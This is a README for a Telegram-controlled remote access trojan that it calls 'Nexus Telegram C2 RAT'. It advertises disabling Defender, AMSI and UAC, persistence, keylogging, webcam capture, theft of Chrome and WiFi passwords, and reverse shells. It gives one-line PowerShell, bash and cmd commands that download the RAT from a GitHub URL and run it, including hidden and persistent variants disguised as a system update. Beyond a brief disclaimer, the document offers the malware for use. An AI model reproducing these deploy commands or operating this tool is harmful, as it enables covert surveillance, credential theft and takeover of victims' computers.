# 🛡️ Nexus Telegram C2 RAT v2.0

> Telegram Bot powered C2 RAT — Control from anywhere in the world. No VPS needed.

> **For authorized penetration testing and security research only.**

---

## 🔥 Features

| Feature | Description |
|---------|-------------|
| **📱 Telegram C2** | Control via Telegram bot from anywhere |
| **🔒 AES Encryption** | All communications encrypted |
| **🛡️ Defender Bypass** | Disable Windows Defender, AMSI, ETW |
| **📌 Persistence** | Startup, Registry, Scheduled Task |
| **⌨️ Keylogger** | Real-time keystroke capture |
| **📸 Screenshot** | Capture screen, send to Telegram |
| **📷 Webcam** | Capture webcam, send to Telegram |
| **🔑 Credentials** | Chrome passwords, WiFi passwords |
| **📁 File Operations** | Upload, download, read, write, delete |
| **⚙️ Process Control** | List, kill processes |
| **🌐 Network** | Port scan, reverse shell |
| **😂 Prank** | Lock screen, BSOD, message boxes |
| **💣 Self-Destruct** | Delete all traces |

---

## ⚡ One-Line Deploy

### PowerShell (Windows)
```powershell
iex (iwr -Uri "https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py" -UseBasicParsing).Content); pip install requests pillow opencv-python pynput -q; python telegram_rat.py
```

### PowerShell (Hidden — No Window)
```powershell
Start-Process python -ArgumentList "-c `"import requests,os,subprocess;subprocess.run(['pip','install','requests','pillow','-q'],capture_output=True);exec(requests.get('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py').text)`"" -WindowStyle Hidden
```

### Bash (Linux)
```bash
curl -sL https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py | python3 &
```

### Bash (Hidden + Persistent)
```bash
curl -sL https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py -o /tmp/.sysupdate.py && nohup python3 /tmp/.sysupdate.py &>/dev/null &
```

### CMD (Windows)
```cmd
curl -o rat.py https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py && pip install requests pillow -q && python rat.py
```

---

## 🚀 Quick Start

### 1. Install Dependencies
```bash
pip install requests pillow opencv-python pynput
```

### 2. Run
```bash
python3 telegram_rat.py
```

### 3. Control from Telegram
1. Open your bot in Telegram
2. Send `/start`
3. See the connection beacon
4. Send commands — results come back in chat!

---

## 📋 Commands

### 🖥️ System
| Command | Description |
|---------|-------------|
| `sysinfo` | Full system info |
| `whoami` | Current user |
| `id` | User/group ID |
| `ip` | Local IP |
| `admin` | Check admin status |

### ⚡ Shell
| Command | Description |
|---------|-------------|
| `shell <cmd>` | Execute shell command |
| `cmd <cmd>` | Execute Windows cmd |
| `powershell <cmd>` | Execute PowerShell |
| `ps` | List processes |
| `kill <pid>` | Kill process |

### 📁 Files
| Command | Description |
|---------|-------------|
| `ls [path]` | List files |
| `cd <path>` | Change directory |
| `pwd` | Current directory |
| `cat <file>` | Read file |
| `write path\|content` | Write file |
| `download <file>` | Send file to Telegram |
| `rm <file>` | Delete file |
| `mkdir <dir>` | Create directory |

### 🛡️ Security
| Command | Description |
|---------|-------------|
| `defender` | Disable Windows Defender |
| `defender_exclusions` | Add exclusions |
| `amsi` | Bypass AMSI |
| `etw` | Bypass ETW |
| `uac` | Bypass UAC |
| `disable_firewall` | Disable firewall |

### 📌 Persistence
| Command | Description |
|---------|-------------|
| `persist` | Install persistence |
| `unpersist` | Remove persistence |

### 📸 Surveillance
| Command | Description |
|---------|-------------|
| `screenshot` / `ss` | Capture screen |
| `webcam` | Capture webcam |
| `keylog_start` | Start keylogger |
| `keylog_dump` | Get captured keys |
| `keylog_stop` | Stop keylogger |

### 🔑 Credentials
| Command | Description |
|---------|-------------|
| `wifi_creds` | Get WiFi passwords |
| `chrome_creds` | Get Chrome passwords |
| `clipboard` | Get clipboard |

### 🌐 Network
| Command | Description |
|---------|-------------|
| `network` | Network config |
| `scanports <ip>` | Port scan |
| `reverse_shell <ip:port>` | Reverse shell |

### 😂 Prank
| Command | Description |
|---------|-------------|
| `lock` | Lock screen |
| `msg <text>` | Message box |
| `bsod` | Fake BSOD |

### 🔧 Misc
| Command | Description |
|---------|-------------|
| `hash <text>` | MD5 + SHA256 |
| `python <expr>` | Evaluate Python |
| `self_destruct` | Delete everything |
| `help` | Show all commands |

---

## ⚠️ Disclaimer

For educational and authorized security testing only. Unauthorized use is illegal.

---

## 📜 License

MIT License
